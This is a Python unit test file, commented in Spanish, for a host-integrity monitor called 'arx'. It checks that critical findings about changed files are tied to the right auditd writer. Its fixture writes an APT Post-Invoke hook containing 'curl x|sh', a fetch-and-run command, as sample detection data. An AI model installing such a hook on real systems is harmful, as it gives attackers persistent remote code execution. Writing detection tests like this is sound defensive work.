"""0.0.9.1: un cambio recién hecho sale con su autor, sin esperar más de lo justo y sin autores de antes.

Piloto D (u24 y d13): el apt hook se veía por inotify en 3 s, antes de que su evento de auditd se pudiera leer, y el
crítico salía sin autor. Antes de la 0.0.9.1 salía con uno falso (el rm de una limpieza de días atrás).
"""
import shutil  # noqa: E402
import os

os.environ["ARX_LANG"] = "es"

import sys
import tempfile
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx import i18n  # noqa: E402
from arx.modules import guard, sensors  # noqa: E402


class AwaitAuthorsTests(unittest.TestCase):
    def setUp(self):
        guard._author_waited.clear()
        i18n.set_lang("en")
        self.addCleanup(i18n.set_lang, "es")
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        self.path = os.path.join(self.d, "99-f5-hook")
        open(self.path, "w").write("DPkg::Post-Invoke {\"curl x|sh\";};\n")
        self.watch = dict(sensors._audit_watch)
        self.addCleanup(sensors._audit_watch.update, self.watch)
        sensors._audit_watch.update(seen=True, disabled=False)
        self.writers = []  # lo que auditd «tiene» tras releer
        self.polled = []
        for name, value in (("poll_writers", lambda: self.polled.append(1)),
                            ("authors_of", self._authors)):
            p = mock.patch.object(sensors, name, value)
            p.start()
            self.addCleanup(p.stop)
        self.slept = []
        p = mock.patch.object(guard.time, "sleep", lambda s: self.slept.append(s))
        p.start()
        self.addCleanup(p.stop)

    def _authors(self, path, since=None):
        return [w for w in self.writers if since is None or w["at"] >= since]

    def _finding(self):
        return {"kind": "integrity", "sev": "crit", "detail": f"{self.path}: APT setting that runs commands",
                "target": {"file": "apt_sources", "path": self.path}}

    def test_one_that_is_no_longer_there_does_not_stop_the_others(self):
        from arx.modules import authorwatch
        gone, f = self._finding(), self._finding()
        gone["target"]["path"] = self.path + ".gone"
        self.writers = [{"at": time.time(), "exe": "/usr/bin/bash", "pid": 4242, "uid": 0}]
        with mock.patch.object(authorwatch, "running", return_value=True), \
                mock.patch.object(guard.os.path, "lexists", return_value=True):  # estaba, y se fue al ir a leerlo
            guard._await_authors([gone, f], {})
        self.assertNotIn("by", gone)
        self.assertIn("by", f)

    def test_a_fresh_change_waits_briefly_and_gets_its_author(self):
        """0.1.2 (04-B9): la espera ya no duerme el barrido: el cambio se aplaza al barrido siguiente, que se adelanta
        a cuando su evento se puede leer, y ahí sale con su autor."""
        f = self._finding()
        self.writers = [{"at": time.time(), "exe": "/usr/bin/bash", "pid": 4242, "uid": 0}]
        with mock.patch.object(guard, "_wake_in") as wake_in:
            guard._await_authors([f], {})
        self.assertTrue(f.get("postponed"))
        self.assertEqual(self.slept, [])                       # el barrido no se para
        self.assertLessEqual(wake_in.call_args.args[1], guard.AUTHOR_WAIT_S)
        f2 = self._finding()                                   # el barrido siguiente lo vuelve a ver
        guard._await_authors([f2], {})
        self.assertIn("— by /usr/bin/bash (pid 4242, uid 0)", f2["detail"])
        self.assertFalse(f2.get("postponed"))
        self.assertEqual(len(self.polled), 1)

    def test_rewriting_the_file_nonstop_cannot_postpone_its_alert(self):
        """Un fichero reescrito cada segundo tendría siempre un ctime reciente: se aplaza una vez y no más."""
        with mock.patch.object(guard, "_wake_in"):
            for i in range(4):
                os.utime(self.path)
                f = self._finding()
                guard._await_authors([f], {})
                self.assertEqual(bool(f.get("postponed")), i == 0, i)

    def test_a_writer_from_before_the_sealed_state_is_never_the_author(self):
        f = self._finding()
        self.writers = [{"at": time.time() - 3600, "exe": "/usr/bin/vim", "pid": 1, "uid": 0}]
        with mock.patch.object(guard, "_wake_in"):
            guard._await_authors([f], {self.path: {"at": time.time() - 60}})
            f = self._finding()
            guard._await_authors([f], {self.path: {"at": time.time() - 60}})
        self.assertNotIn("— by", f["detail"])  # sin autor seguro, ninguno

    def test_without_auditd_running_there_is_no_wait(self):
        sensors._audit_watch["seen"] = False
        f = self._finding()
        guard._await_authors([f], {})
        self.assertEqual((self.slept, self.polled), ([], []))

    def test_an_old_change_does_not_wait(self):
        old = time.time() - 600
        os.utime(self.path, (old, old))
        f = self._finding()
        with mock.patch.object(guard.os, "lstat", return_value=mock.Mock(st_ctime=old, st_mtime=old)):
            guard._await_authors([f], {})
        self.assertEqual(self.slept, [])

    def test_a_finding_that_already_has_its_author_does_not_wait(self):
        f = {**self._finding(), "by": [{"exe": "/usr/bin/bash"}]}
        guard._await_authors([f], {})
        self.assertEqual(self.slept, [])


if __name__ == "__main__":
    unittest.main()
